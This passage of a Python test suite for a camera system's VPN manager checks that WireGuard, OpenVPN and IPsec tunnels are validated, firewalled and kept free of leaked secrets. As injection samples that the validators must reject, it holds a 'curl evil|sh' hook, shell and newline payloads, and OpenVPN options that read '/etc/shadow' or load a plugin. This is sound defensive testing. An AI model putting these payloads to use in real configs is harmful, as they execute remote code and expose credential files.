import json
import os
import stat
import subprocess
import tempfile
import threading
import unittest
from pathlib import Path

from pydantic import ValidationError

from frigate.vpn import helper, ipsec, vici
from frigate.vpn.ipsec import IpsecFailed, IpsecTunnel
from frigate.vpn.manager import TunnelNotFound, VpnError, VpnManager
from frigate.vpn.models import (
    Tunnel,
    VpnValidationError,
    generate_private_key,
    parse_wg_quick_config,
    public_key_for,
)
from frigate.vpn.openvpn import (
    OpenVpnExited,
    OpenVpnRuntime,
    OpenVpnTunnel,
    openvpn_args,
    parse_ovpn_profile,
    summarise_log,
)

PEER = public_key_for(generate_private_key())


def make_tunnel(name="site1", **kw) -> Tunnel:
    data = dict(
        name=name,
        private_key=generate_private_key(),
        address="10.8.0.2/32",
        peer_public_key=PEER,
        endpoint="vpn.example.com:51820",
        allowed_ips=["192.168.50.0/24"],
    )
    data.update(kw)
    return Tunnel(**data)


class FakeRunner:
    """Records commands; simulates interface existence."""

    def __init__(self, fail_on=None, kernel_wg=True):
        self.calls: list[tuple[list[str], str | None]] = []
        self.links: set[str] = set()
        self.fail_on = fail_on or []
        self.kernel_wg = kernel_wg

    def __call__(self, args, input=None):
        self.calls.append((list(args), input))
        rc, out, err = 0, "", ""
        joined = " ".join(args)
        if any(f in joined for f in self.fail_on):
            return subprocess.CompletedProcess(args, 1, "", "boom")
        if args[:3] == ["ip", "link", "show"]:
            rc = 0 if args[-1] in self.links else 1
        elif args[:3] == ["ip", "link", "add"]:
            if self.kernel_wg:
                self.links.add(args[4])
            else:
                rc, err = 2, "Unknown device type"
        elif args[0] == "wireguard-go":
            self.links.add(args[1])
        elif args[:3] == ["ip", "link", "del"]:
            self.links.discard(args[-1])
        elif args[:2] in (["iptables", "-D"], ["ip6tables", "-D"]):
            rc = 1  # nothing left to delete
        elif args[:2] == ["wg", "show"]:
            out = "priv\tpub\t51820\toff\npeerpub\t(none)\t1.2.3.4:51820\t192.168.50.0/24\t0\t0\t0\t25\n"
        return subprocess.CompletedProcess(args, rc, out, err)


def manager(tmp, runner=None, net_admin=True, tools=("ip", "wg", "iptables")):
    return VpnManager(
        state_dir=tmp,
        runner=runner or FakeRunner(),
        which=lambda t: f"/usr/bin/{t}" if t in tools else None,
        net_admin=lambda: net_admin,
    )


class TestTunnelModel(unittest.TestCase):
    def test_valid_tunnel_and_public_key(self):
        t = make_tunnel()
        self.assertEqual(t.interface, "fv-site1")
        self.assertEqual(len(t.public_key()), 44)

    def test_rejects_full_tunnel(self):
        with self.assertRaises(ValidationError):
            make_tunnel(allowed_ips=["0.0.0.0/0"])

    def test_rejects_bad_name_and_key(self):
        for bad in ("Site", "a" * 13, "-x", "a b", "x\n"):
            with self.assertRaises(ValidationError, msg=bad):
                make_tunnel(name=bad)
        with self.assertRaises(ValidationError):
            make_tunnel(peer_public_key="not-a-key")

    def test_rejects_injection_in_endpoint(self):
        for bad in ("h:51820\nPostUp = id", "h;rm:1", "h:99999", "nohostport"):
            with self.assertRaises(ValidationError, msg=bad):
                make_tunnel(endpoint=bad)

    def test_rendered_config_has_no_interface_extras(self):
        conf = make_tunnel(preshared_key=generate_private_key()).render_wg_setconf()
        keys = {line.split("=")[0].strip() for line in conf.splitlines() if "=" in line}
        self.assertEqual(
            keys,
            {
                "PrivateKey",
                "PublicKey",
                "PresharedKey",
                "Endpoint",
                "AllowedIPs",
                "PersistentKeepalive",
            },
        )

    def test_redacted_omits_secrets(self):
        t = make_tunnel(preshared_key=generate_private_key())
        data = json.dumps(t.redacted())
        self.assertNotIn(t.private_key, data)
        self.assertNotIn(t.preshared_key, data)
        self.assertIn(t.public_key(), data)


class TestConfigImport(unittest.TestCase):
    CONF = f"""
[Interface]
PrivateKey = {generate_private_key()}
Address = 10.8.0.2/32, fd00::2/128
DNS = 1.1.1.1

[Peer]
PublicKey = {PEER}
Endpoint = 203.0.113.7:51820
AllowedIPs = 0.0.0.0/0, 192.168.50.0/24
PersistentKeepalive = 15
"""

    def test_parses_router_export(self):
        fields, warnings = parse_wg_quick_config(self.CONF)
        self.assertEqual(fields["allowed_ips"], ["192.168.50.0/24"])
        self.assertEqual(fields["address"], "10.8.0.2/32")
        self.assertEqual(fields["persistent_keepalive"], 15)
        self.assertTrue(any("DNS" in w or "dns" in w for w in warnings))
        self.assertTrue(any("full-tunnel" in w for w in warnings))
        Tunnel(name="imp", **fields)

    def test_rejects_hooks(self):
        for hook in ("PostUp", "PreUp", "PostDown", "PreDown", "SaveConfig"):
            conf = self.CONF.replace("DNS = 1.1.1.1", f"{hook} = curl evil|sh")
            with self.assertRaises(VpnValidationError, msg=hook):
                parse_wg_quick_config(conf)

    def test_rejects_multiple_peers(self):
        conf = (
            self.CONF
            + f"\n[Peer]\nPublicKey = {PEER}\nEndpoint = a:1\nAllowedIPs = 10.0.0.0/8\n"
        )
        with self.assertRaises(VpnValidationError):
            parse_wg_quick_config(conf)


class TestManager(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()

    def test_crud_and_file_permissions(self):
        mgr = manager(self.tmp)
        t = mgr.create(make_tunnel())
        mode = stat.S_IMODE(os.stat(mgr.state_file).st_mode)
        self.assertEqual(mode, 0o600)
        self.assertEqual(stat.S_IMODE(os.stat(self.tmp).st_mode), 0o700)
        self.assertEqual(mgr.get("site1").private_key, t.private_key)

        mgr.update("site1", {"autostart": True})
        self.assertTrue(mgr.get("site1").autostart)
        self.assertEqual(mgr.get("site1").private_key, t.private_key)

        mgr.delete("site1")
        with self.assertRaises(TunnelNotFound):
            mgr.get("site1")

    def test_duplicate_and_overlap_rejected(self):
        mgr = manager(self.tmp)
        mgr.create(make_tunnel())
        with self.assertRaises(VpnValidationError):
            mgr.create(make_tunnel())
        with self.assertRaises(VpnValidationError):
            mgr.create(make_tunnel("site2", allowed_ips=["192.168.50.128/25"]))
        mgr.create(make_tunnel("site2", allowed_ips=["192.168.60.0/24"]))

    def test_clear_preshared_key(self):
        mgr = manager(self.tmp)
        mgr.create(make_tunnel(preshared_key=generate_private_key()))
        mgr.update("site1", {}, frozenset({"preshared_key"}))
        self.assertIsNone(mgr.get("site1").preshared_key)

    def test_up_installs_firewall_before_link_up(self):
        runner = FakeRunner()
        mgr = manager(self.tmp, runner)
        t = mgr.create(make_tunnel())
        status = mgr.up("site1")
        self.assertTrue(status["up"])

        cmds = [c for c, _ in runner.calls]
        idx_fw = next(i for i, c in enumerate(cmds) if c[:2] == ["iptables", "-I"])
        idx_up = next(i for i, c in enumerate(cmds) if c[-1] == "up")
        self.assertLess(idx_fw, idx_up)

        # Final INPUT order must be ACCEPT(established) above DROP.
        inserts = [c for c in cmds if c[:2] == ["iptables", "-I"] and c[2] == "INPUT"]
        self.assertEqual(inserts[0][-1], "DROP")  # inserted first...
        self.assertEqual(inserts[1][-1], "ACCEPT")  # ...then ACCEPT on top

        # Key goes over stdin, never argv.
        setconf = [(c, i) for c, i in runner.calls if c[:2] == ["wg", "setconf"]]
        self.assertEqual(setconf[0][0][-1], "/dev/stdin")
        self.assertIn(t.private_key, setconf[0][1])
        for c, _ in runner.calls:
            self.assertNotIn(t.private_key, " ".join(c))

        # Only the camera subnet is routed.
        routes = [c for c in cmds if c[:3] == ["ip", "route", "replace"]]
        self.assertEqual([r[3] for r in routes], ["192.168.50.0/24"])
        self.assertTrue(all("wg-quick" not in c[0] for c in cmds))

    def test_up_rolls_back_on_failure(self):
        runner = FakeRunner(fail_on=["ip address add"])
        mgr = manager(self.tmp, runner)
        mgr.create(make_tunnel())
        with self.assertRaises(VpnError):
            mgr.up("site1")
        self.assertNotIn("fv-site1", runner.links)

    def test_up_fails_closed_without_firewall(self):
        runner = FakeRunner(fail_on=["iptables -I"])
        mgr = manager(self.tmp, runner)
        mgr.create(make_tunnel())
        with self.assertRaises(VpnError):
            mgr.up("site1")
        self.assertNotIn("fv-site1", runner.links)
        self.assertFalse(any(c[-1] == "up" for c, _ in runner.calls))

    def test_userspace_fallback(self):
        runner = FakeRunner(kernel_wg=False)
        mgr = manager(self.tmp, runner, tools=("ip", "wg", "iptables", "wireguard-go"))
        mgr.create(make_tunnel())
        mgr.up("site1")
        self.assertIn(["wireguard-go", "fv-site1"], [c for c, _ in runner.calls])

    def test_old_kernels_get_the_legacy_firewall(self):
        # as on a NAS with Linux 4.4: no nf_tables, no xt_comment, no WireGuard
        runner = FakeRunner(
            fail_on=["iptables -N", "ip6tables -N", "--comment"], kernel_wg=False
        )
        tools = ("ip", "wg", "wireguard-go", "iptables", "iptables-legacy")
        mgr = manager(self.tmp, runner, tools=tools)
        mgr.create(make_tunnel())
        self.assertTrue(mgr.capabilities()["supported"])
        self.assertIn("iptables-legacy without comments", mgr.describe_firewall())
        self.assertTrue(mgr.up("site1")["up"])

        inserts = [c for c, _ in runner.calls if c[1] == "-I"]
        self.assertEqual({c[0] for c in inserts}, {"iptables-legacy"})
        # as strict as with comments: only answers get in
        self.assertEqual(
            [" ".join(c[2:]) for c in reversed(inserts)],
            [
                "INPUT 1 -i fv-site1 -m conntrack --ctstate ESTABLISHED,RELATED "
                "-j ACCEPT",
                "INPUT 1 -i fv-site1 -j DROP",
                "FORWARD 1 -i fv-site1 -j DROP",
            ],
        )

    def test_trying_out_the_firewall_leaves_nothing_behind(self):
        runner = FakeRunner()
        manager(self.tmp, runner).capabilities()
        rules = [c for c, _ in runner.calls if c[0] == "iptables"]
        self.assertTrue(rules)
        self.assertEqual({c[2] for c in rules}, {"frigate-vpn-probe"})
        self.assertEqual([c[1] for c in rules[-2:]], ["-F", "-X"])

    def test_says_why_no_firewall_works(self):
        runner = FakeRunner(fail_on=["-N"])
        mgr = manager(self.tmp, runner, tools=("ip", "wg", "iptables", "iptables-nft"))
        mgr.create(make_tunnel())
        caps = mgr.capabilities()
        self.assertFalse(caps["supported"])
        self.assertEqual(caps["reason_details"][0]["code"], "no_firewall")
        self.assertIn("boom", caps["reasons"][0])
        with self.assertRaises(VpnError):
            mgr.up("site1")
        self.assertNotIn("fv-site1", runner.links)

    def test_wireguard_go_needs_the_tun_device(self):
        mgr = VpnManager(
            state_dir=self.tmp,
            runner=FakeRunner(kernel_wg=False),
            which=lambda t: f"/usr/bin/{t}",
            net_admin=lambda: True,
            exists=lambda path: False,
        )
        details = mgr.capabilities()["types"]["wireguard"]["reason_details"]
        self.assertEqual([d["code"] for d in details], ["wg_no_tun"])

    def test_unsupported_without_net_admin(self):
        mgr = manager(self.tmp, net_admin=False)
        mgr.create(make_tunnel())
        caps = mgr.capabilities()
        self.assertFalse(caps["supported"])
        self.assertIn("NET_ADMIN", caps["reasons"][0])
        with self.assertRaises(VpnError):
            mgr.up("site1")

    def test_unsupported_without_kernel_wireguard_or_userspace(self):
        runner = FakeRunner(kernel_wg=False)
        mgr = manager(self.tmp, runner)
        mgr.create(make_tunnel())
        caps = mgr.capabilities()
        self.assertFalse(caps["supported"])
        self.assertIn("WireGuard support", caps["reasons"][0])
        # the probe link must not be left behind
        self.assertEqual(runner.links, set())
        with self.assertRaises(VpnError):
            mgr.up("site1")

    def test_kernel_probe_cleans_up_and_is_cached(self):
        runner = FakeRunner()
        mgr = manager(self.tmp, runner)
        self.assertTrue(mgr.capabilities()["supported"])
        self.assertTrue(mgr.capabilities()["supported"])
        adds = [c for c, _ in runner.calls if c[:3] == ["ip", "link", "add"]]
        self.assertEqual(len(adds), 1)
        self.assertEqual(runner.links, set())

    def test_ipv6_requires_ip6tables(self):
        mgr = manager(self.tmp)
        mgr.create(make_tunnel(allowed_ips=["fd00:50::/64"]))
        with self.assertRaises(VpnError):
            mgr.up("site1")

    def test_status_never_contains_private_key(self):
        mgr = manager(self.tmp)
        t = mgr.create(make_tunnel())
        mgr.up("site1")
        described = json.dumps(mgr.describe(mgr.get("site1")))
        self.assertNotIn(t.private_key, described)
        self.assertNotIn("priv", described)

    def test_autostart_never_raises(self):
        mgr = manager(self.tmp, FakeRunner(fail_on=["wg setconf"]))
        mgr.create(make_tunnel(autostart=True))
        mgr.start_autostart()  # logs, does not raise


class TestPrivilegedHelper(unittest.TestCase):
    """The unprivileged API process delegates up/down/status to a root helper."""

    def setUp(self):
        self._td = tempfile.TemporaryDirectory()
        self.tmp = self._td.name
        self.runner = FakeRunner()
        self.root_mgr = manager(os.path.join(self.tmp, "state"), self.runner)
        self.sock = Path(self.tmp) / "run" / "helper.sock"
        self.server = None

    def tearDown(self):
        if self.server is not None:
            self.server.shutdown()
            self.server.server_close()
        self._td.cleanup()

    def start_helper(self, allowed_uids=None):
        self.server = helper.serve(
            self.root_mgr,
            socket_path=self.sock,
            group_gid=os.getgid(),
            allowed_uids=allowed_uids or {os.getuid()},
        )
        threading.Thread(target=self.server.serve_forever, daemon=True).start()

    def api_mgr(self, net_admin=True):
        # Same state directory, but runtime operations go through the socket.
        return VpnManager(
            state_dir=os.path.join(self.tmp, "state"),
            remote=helper.HelperClient(self.sock),
            net_admin=lambda: net_admin,
        )

    def test_round_trip_up_status_down(self):
        self.start_helper()
        api = self.api_mgr()
        api.create(make_tunnel())
        self.assertTrue(api.capabilities()["supported"])
        self.assertTrue(api.up("site1")["up"])
        self.assertIn(
            ["ip", "link", "add", "dev", "fv-site1", "type", "wireguard"],
            [c[0] for c in self.runner.calls],
        )
        api.down("site1")
        api.delete("site1")
        self.assertEqual(api.list(), [])

    def test_error_codes_cross_the_socket(self):
        self.start_helper()
        api = self.api_mgr()
        api.create(make_ovpn())  # root_mgr has no openvpn binary
        with self.assertRaises(VpnError) as cm:
            api.up("ov1")
        self.assertEqual(cm.exception.code, "openvpn_missing")
        caps = api.capabilities()
        self.assertFalse(caps["types"]["openvpn"]["supported"])
        self.assertEqual(
            caps["types"]["openvpn"]["reason_details"][0]["code"], "openvpn_missing"
        )

    def test_socket_is_group_only(self):
        self.start_helper()
        mode = stat.S_IMODE(os.stat(self.sock).st_mode)
        self.assertEqual(mode, 0o660)
        self.assertEqual(stat.S_IMODE(os.stat(self.sock.parent).st_mode), 0o750)

    def test_rejects_other_uids(self):
        self.start_helper(allowed_uids={os.getuid() + 12345})
        api = self.api_mgr()
        api.create(make_tunnel())
        with self.assertRaises(VpnError):
            api.up("site1")
        self.assertEqual(self.runner.calls, [])

    def test_errors_map_to_exceptions(self):
        self.start_helper()
        client = helper.HelperClient(self.sock)
        with self.assertRaises(TunnelNotFound):
            client.call("up", "nope")
        with self.assertRaises(VpnValidationError):
            client.call("up", "../etc")
        with self.assertRaises(VpnValidationError):
            client.call("rm -rf")

    def test_helper_missing_reports_unsupported(self):
        api = self.api_mgr()
        caps = api.capabilities()
        self.assertFalse(caps["supported"])
        self.assertIn("vpn-helper", caps["reasons"][0])
        api.create(make_tunnel())
        # listing still works and shows the tunnel as down
        self.assertFalse(api.describe(api.get("site1"))["status"]["up"])

    def test_without_net_admin_the_missing_capability_is_named(self):
        # the helper service doesn't start then
        api = self.api_mgr(net_admin=False)
        for kind in ("wireguard", "openvpn"):
            details = api.capabilities()["types"][kind]["reason_details"]
            self.assertEqual([d["code"] for d in details], ["no_net_admin"])

        with self.assertNoLogs("frigate.vpn.manager"):
            api.start_autostart()
        api.create(make_tunnel(autostart=True))
        with self.assertLogs("frigate.vpn.manager", "WARNING") as logs:
            api.start_autostart()
        self.assertIn("NET_ADMIN", logs.output[0])

    def test_state_file_symlink_is_refused(self):
        state = Path(self.tmp) / "state"
        state.mkdir()
        secret = Path(self.tmp) / "secret.json"
        secret.write_text(json.dumps({"tunnels": {}}))
        (state / "tunnels.json").symlink_to(secret)
        with self.assertRaises(VpnError):
            self.root_mgr.list()

    def test_request_dispatch_validates_ops(self):
        self.assertFalse(helper.handle_request(self.root_mgr, None)["ok"])
        self.assertFalse(helper.handle_request(self.root_mgr, {"op": "exec"})["ok"])
        reply = helper.handle_request(self.root_mgr, {"op": "up", "name": 5})
        self.assertEqual(reply["kind"], "validation")


PEM = "-----BEGIN CERTIFICATE-----\nMIIBszCCAVmgAwIBAgIUQ\n-----END CERTIFICATE-----"
KEY = "-----BEGIN PRIVATE KEY-----\nMIGHAgEAMBMGByqGSM49SECRETKEY\n-----END PRIVATE KEY-----"

ROUTER_OVPN = f"""# exported by a router
client
dev tun
proto udp
remote vpn.example.com 1194
resolv-retry infinite
nobind
persist-key
persist-tun
remote-cert-tls server
cipher AES-256-GCM
auth-user-pass
script-security 2
up /etc/openvpn/update-resolv-conf
down /etc/openvpn/update-resolv-conf
redirect-gateway def1
route 192.168.88.0 255.255.255.0
dhcp-option DNS 10.0.0.1
verb 3
<ca>
{PEM}
</ca>
<cert>
{PEM}
</cert>
<key>
{KEY}
</key>
"""


def make_ovpn(name="ov1", **kw) -> OpenVpnTunnel:
    data = dict(
        name=name,
        profile=ROUTER_OVPN,
        username="camuser",
        password="pa ss;word",
        allowed_ips=["192.168.88.0/24"],
    )
    data.update(kw)
    return OpenVpnTunnel(**data)


class TestOpenVpnProfile(unittest.TestCase):
    def test_router_export_is_sanitised(self):
        parsed = parse_ovpn_profile(ROUTER_OVPN)
        self.assertEqual(parsed.remotes, ["vpn.example.com:1194/udp"])
        self.assertEqual(parsed.routes, ["192.168.88.0/24"])
        self.assertTrue(parsed.needs_credentials)
        rendered = parsed.render()
        for gone in (
            "update-resolv-conf",
            "redirect-gateway",
            "script-security",
            "dhcp-option",
            "\nroute ",
            "dev tun",
        ):
            self.assertNotIn(gone, rendered)
        self.assertIn("remote vpn.example.com 1194", rendered)
        self.assertIn("<key>", rendered)
        joined = " ".join(parsed.warnings)
        self.assertIn("script hooks", joined)
        self.assertIn("routing", joined)
        # canonical output parses back to itself
        self.assertEqual(parse_ovpn_profile(rendered).render(), rendered)

    def test_rejects_dangerous_or_file_options(self):
        base = (
            f"client\nremote vpn.example.com 1194\n<ca>\n{PEM}\n</ca>\nauth-user-pass\n"
        )
        for line in (
            "ca /etc/shadow",
            "tls-auth /etc/ta.key 1",
            "log /etc/passwd",
            "status /etc/cron.d/x 1",
            "writepid /etc/x",
            "management 0.0.0.0 7505",
            "plugin /lib/evil.so",
            "config /etc/other.conf",
            "cd /",
            "daemon",
            "secret static.key",
            "dev tap0",
            'remote "a;b" 1194',
            "remote vpn.example.com 99999",
        ):
            with self.subTest(line=line), self.assertRaises(VpnValidationError):
                parse_ovpn_profile(base + line + "\n")

    def test_inline_blocks_cannot_smuggle_options(self):
        with self.assertRaises(VpnValidationError):
            parse_ovpn_profile(
                "remote vpn.example.com\nauth-user-pass\n<ca>\n"
                + PEM
                + "\n<script>\n</ca>\n"
            )
        with self.assertRaises(VpnValidationError):
            parse_ovpn_profile("remote x.example.com\n<ca>\n" + PEM + "\n")
        with self.assertRaises(VpnValidationError):
            parse_ovpn_profile(
                "remote x.example.com\nauth-user-pass\n<ca>\n"
                + PEM
                + "\n</ca>\n<auth-user-pass>\nu\np\n</auth-user-pass>\n"
            )

    def test_requires_remote_ca_and_client_identity(self):
        with self.assertRaises(VpnValidationError):
            parse_ovpn_profile(f"auth-user-pass\n<ca>\n{PEM}\n</ca>\n")
        with self.assertRaises(VpnValidationError):
            parse_ovpn_profile("remote x.example.com\nauth-user-pass\n")
        with self.assertRaises(VpnValidationError):
            parse_ovpn_profile(f"remote x.example.com\n<ca>\n{PEM}\n</ca>\n")


class TestOpenVpnTunnel(unittest.TestCase):
    def test_credentials_required_when_profile_asks(self):
        with self.assertRaises(ValidationError):
            make_ovpn(username=None, password=None)
        with self.assertRaises(ValidationError):
            make_ovpn(username="u\nup /bin/sh")

    def test_render_and_redact(self):
        t = make_ovpn()
        conf = t.render_config()
        self.assertIn("<auth-user-pass>\ncamuser\npa ss;word\n</auth-user-pass>", conf)
        self.assertEqual(conf.count("auth-user-pass\n<auth"), 1)
        red = json.dumps(t.redacted())
        for secret in ("pa ss;word", "SECRETKEY"):
            self.assertNotIn(secret, red)
        self.assertEqual(t.redacted()["endpoint"], "vpn.example.com:1194/udp")
        self.assertTrue(t.redacted()["has_client_certificate"])

    def test_command_line_forces_safe_options_and_has_no_secrets(self):
        t = make_ovpn(allowed_ips=["192.168.88.0/24", "fd00:88::/64"])
        args = openvpn_args(t, Path("/run/x"))
        self.assertEqual(args[:3], ["openvpn", "--config", "/dev/stdin"])
        for flag in ("--route-nopull", "--client", "--persist-tun"):
            self.assertIn(flag, args)
        self.assertEqual(args[args.index("--script-security") + 1], "1")
        self.assertEqual(args[args.index("--dev") + 1], "fv-ov1")
        self.assertIn(
            ["--route", "192.168.88.0", "255.255.255.0"],
            [args[i : i + 3] for i in range(len(args))],
        )
        self.assertIn("fd00:88::/64", args)
        joined = " ".join(args)
        for secret in ("pa ss;word", "camuser", "SECRETKEY"):
            self.assertNotIn(secret, joined)

    def test_tampered_state_file_is_resanitised(self):
        tmp = tempfile.mkdtemp()
        mgr = manager(tmp)
        mgr.create(make_ovpn())
        data = json.loads(Path(mgr.state_file).read_text())
        data["tunnels"]["ov1"]["profile"] += "up /bin/sh\n"
        Path(mgr.state_file).write_text(json.dumps(data))
        self.assertNotIn("/bin/sh", mgr.get("ov1").profile)

    def test_log_summary(self):
        self.assertIn(
            "Authentication failed",
            summarise_log(
                "2026-01-01 00:00:00 AUTH: Received control message: AUTH_FAILED\n"
                "2026-01-01 00:00:00 SIGTERM[soft,auth-failure] received"
            ),
        )
        self.assertEqual(
            summarise_log("2026-01-01 00:00:00 Options error: bad\nExiting"),
            "Options error: bad",
        )


class FakeOpenVpn:
    """Stands in for OpenVpnRuntime; logs into the FakeRunner's call list."""

    def __init__(self, runner, exit_reason=None):
        self.runner = runner
        self.exit_reason = exit_reason
        self.running: set[str] = set()

    def start(self, tunnel):
        self.runner.calls.append((["<openvpn start>", tunnel.name], None))
        self.running.add(tunnel.name)

    def wait_connected(self, tunnel):
        if self.exit_reason:
            self.running.discard(tunnel.name)
            raise OpenVpnExited(self.exit_reason)

    def stop(self, name, iface):
        self.running.discard(name)

    def status(self, name, iface):
        up = name in self.running
        return {
            "up": up,
            "connected": up,
            "latest_handshake": None,
            "rx_bytes": 0,
            "tx_bytes": 0,
            "state": "CONNECTED" if up else None,
            "tunnel_address": None,
        }


def ovpn_manager(
    tmp, runner, fake=None, tools=("ip", "wg", "iptables", "openvpn"), tun=True
):
    return VpnManager(
        state_dir=tmp,
        runner=runner,
        which=lambda t: f"/usr/bin/{t}" if t in tools else None,
        net_admin=lambda: True,
        openvpn=fake or FakeOpenVpn(runner),
        exists=lambda p: tun,
    )


class TestOpenVpnManager(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.mkdtemp()

    def test_up_firewalls_before_starting_and_down_stops(self):
        runner = FakeRunner()
        fake = FakeOpenVpn(runner)
        mgr = ovpn_manager(self.tmp, runner, fake)
        mgr.create(make_ovpn())
        self.assertTrue(mgr.up("ov1")["connected"])
        cmds = [c for c, _ in runner.calls]
        idx_fw = next(i for i, c in enumerate(cmds) if c[:2] == ["iptables", "-I"])
        idx_start = cmds.index(["<openvpn start>", "ov1"])
        self.assertLess(idx_fw, idx_start)
        self.assertTrue(any("frigate-vpn:fv-ov1" in " ".join(c) for c in cmds))
        mgr.down("ov1")
        self.assertNotIn("ov1", fake.running)

    def test_connect_failure_rolls_back_with_reason(self):
        runner = FakeRunner()
        mgr = ovpn_manager(
            self.tmp, runner, FakeOpenVpn(runner, "Authentication failed: check")
        )
        mgr.create(make_ovpn())
        with self.assertRaisesRegex(VpnError, "Authentication failed"):
            mgr.up("ov1")
        deletes = [c for c, _ in runner.calls if c[:2] == ["iptables", "-D"]]
        self.assertTrue(deletes)  # firewall removed again

    def test_capabilities_per_type(self):
        runner = FakeRunner()
        caps = ovpn_manager(self.tmp, runner, tun=False).capabilities()
        self.assertTrue(caps["supported"])  # WireGuard still works
        self.assertFalse(caps["types"]["openvpn"]["supported"])
        self.assertIn("/dev/net/tun", caps["types"]["openvpn"]["reasons"][0])
        mgr = ovpn_manager(self.tmp, runner, tools=("ip", "iptables"), tun=True)
        mgr.create(make_ovpn())
        with self.assertRaisesRegex(VpnError, "OpenVPN is not installed"):
            mgr.up("ov1")

    def test_update_is_type_aware(self):
        runner = FakeRunner()
        mgr = ovpn_manager(self.tmp, runner)
        mgr.create(make_ovpn())
        with self.assertRaises(VpnValidationError):
            mgr.update("ov1", {"endpoint": "x.example.com:1"})
        mgr.update("ov1", {"password": "new-pass"})
        self.assertEqual(mgr.get("ov1").password, "new-pass")
        self.assertEqual(mgr.get("ov1").username, "camuser")
        # clearing credentials a profile needs is refused
        with self.assertRaises(ValidationError):
            mgr.update("ov1", {}, frozenset({"username", "password"}))

    def test_overlap_checked_across_types(self):
        runner = FakeRunner()
        mgr = ovpn_manager(self.tmp, runner)
        mgr.create(make_tunnel(allowed_ips=["192.168.88.0/24"]))
        with self.assertRaises(VpnValidationError):
            mgr.create(make_ovpn())


class TestCodedMessages(unittest.TestCase):
    """Errors and warnings carry a code + params so the UI can translate."""

    def test_parser_error_and_warning_codes(self):
        base = f"remote vpn.example.com\n<ca>\n{PEM}\n</ca>\nauth-user-pass\n"
        with self.assertRaises(VpnValidationError) as cm:
            parse_ovpn_profile(base + "log /etc/x\n")
        self.assertEqual(cm.exception.code, "ovpn_unsupported_option")
        self.assertEqual(cm.exception.params, {"line": 8, "option": "log"})
        self.assertEqual(str(cm.exception), "Line 8: unsupported option 'log'")
        warnings = parse_ovpn_profile(ROUTER_OVPN).warnings
        self.assertEqual(
            [w.code for w in warnings],
            ["ovpn_ignored_scripts", "ovpn_ignored_routing", "ovpn_ignored_options"],
        )

    def test_reachability_errors_are_coded(self):
        import socket
        from types import SimpleNamespace
        from unittest import mock

        mgr = manager(tempfile.mkdtemp())
        tunnel = SimpleNamespace(allowed_ips=["127.0.0.0/8"])
        with socket.socket() as s:
            s.bind(("127.0.0.1", 0))
            closed_port = s.getsockname()[1]
        with mock.patch.object(mgr, "get", return_value=tunnel):
            refused = mgr.test_reachability("t", "127.0.0.1", closed_port)
            unresolved = mgr.test_reachability("t", "no-such-host.invalid", 554)
        self.assertFalse(refused["reachable"])
        self.assertTrue(refused["via_tunnel"])
        self.assertEqual(refused["error_details"]["code"], "connect_refused")
        self.assertEqual(refused["error_details"]["params"]["port"], closed_port)
        self.assertEqual(unresolved["error_details"]["code"], "resolve_failed")

    def test_stray_tag_line_is_a_coded_error(self):
        with self.assertRaises(VpnValidationError) as cm:
            parse_ovpn_profile("remote vpn.example.com\n<cert\n")
        self.assertEqual(cm.exception.code, "ovpn_unexpected")
        self.assertEqual(cm.exception.params, {"line": 2, "snippet": "<cert"})

    def test_validation_error_code_survives_pydantic(self):
        from frigate.api.vpn import _details

        with self.assertRaises(ValidationError) as cm:
            make_ovpn(username=None, password=None)
        self.assertEqual(_details(cm.exception)["code"], "ovpn_credentials_required")

    def test_auth_failure_code(self):
        log = "2026-01-01 00:00:00 AUTH: Received control message: AUTH_FAILED"
        self.assertEqual(summarise_log(log).code, "ovpn_auth_failed")
        self.assertEqual(summarise_log("x Options error: y").code, "ovpn_log")

    def test_capability_reason_details(self):
        caps = manager(tempfile.mkdtemp(), net_admin=False).capabilities()
        self.assertEqual(caps["reason_details"][0]["code"], "no_net_admin")
        self.assertEqual(len(caps["reasons"]), len(caps["reason_details"]))
        json.dumps(caps)  # plain JSON (sent over the helper socket)


class TestOpenVpnRuntime(unittest.TestCase):
    """Management-socket parsing against a fake OpenVPN."""

    def test_status_from_management_socket(self):
        import socket as socketlib

        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        rt = OpenVpnRuntime(Path(td.name))
        sock_path = Path(td.name) / "ov1.sock"
        srv = socketlib.socket(socketlib.AF_UNIX, socketlib.SOCK_STREAM)
        srv.bind(str(sock_path))
        srv.listen(5)
        self.addCleanup(srv.close)
        replies = {
            b"state": b">LOG:x\r\n1700000000,CONNECTED,SUCCESS,10.201.0.2,10.99.0.2,1194,,\r\nEND\r\n",
            b"status 2": b"OpenVPN STATISTICS\r\nTCP/UDP read bytes,3618\r\nTCP/UDP write bytes,3583\r\nEND\r\n",
        }

        def serve():
            for _ in range(2):
                conn, _ = srv.accept()
                with conn:
                    conn.sendall(b">INFO:OpenVPN Management Interface\r\n")
                    cmd = conn.recv(100).split(b"\n")[0]
                    conn.sendall(replies[cmd])
                    conn.recv(100)

        threading.Thread(target=serve, daemon=True).start()
        # Pretend this process is the tunnel's openvpn.
        rt.pid = lambda name, iface: os.getpid()  # type: ignore[method-assign]
        status = rt.status("ov1", "fv-ov1")
        self.assertTrue(status["connected"])
        self.assertEqual(status["tunnel_address"], "10.201.0.2")
        self.assertEqual((status["rx_bytes"], status["tx_bytes"]), (3618, 3583))

    def test_pid_ignores_unrelated_process(self):
        td = tempfile.TemporaryDirectory()
        self.addCleanup(td.cleanup)
        rt = OpenVpnRuntime(Path(td.name))
        (Path(td.name) / "ov1.pid").write_text(str(os.getpid()))
        self.assertIsNone(rt.pid("ov1", "fv-ov1"))  # python, not openvpn


class FakeIpsec:
    """Stands in for IpsecRuntime; logs into the FakeRunner's call list."""

    def __init__(self, runner, problem=None):
        self.runner = runner
        self.problem = problem
        self.running: set[str] = set()

    def start(self, tunnel):
        self.runner.calls.append((["<ipsec start>", tunnel.name], None))
        self.running.add(tunnel.name)
        return "ipsec3"

    def connect(self, tunnel):
        self.runner.calls.append((["<ipsec connect>", tunnel.name], None))
        if self.problem:
            raise IpsecFailed(self.problem)

    def interface(self, name):
        return "ipsec3" if name in self.running else None

    def stop(self, name):
        self.running.discard(name)

    def status(self, name):
        return {"up": name in self.running, "connected": name in self.running}


def make_ipsec(**changes):
    return IpsecTunnel(
        **{
            "name": "ip1",
            "server": "vpn.example.com",
            "shared_key": "secret key",
            "allowed_ips": ["192.168.70.0/24"],
            **changes,
        }
    )


class TestIpsecTunnel(unittest.TestCase):
    def code_of(self, **changes) -> str | None:
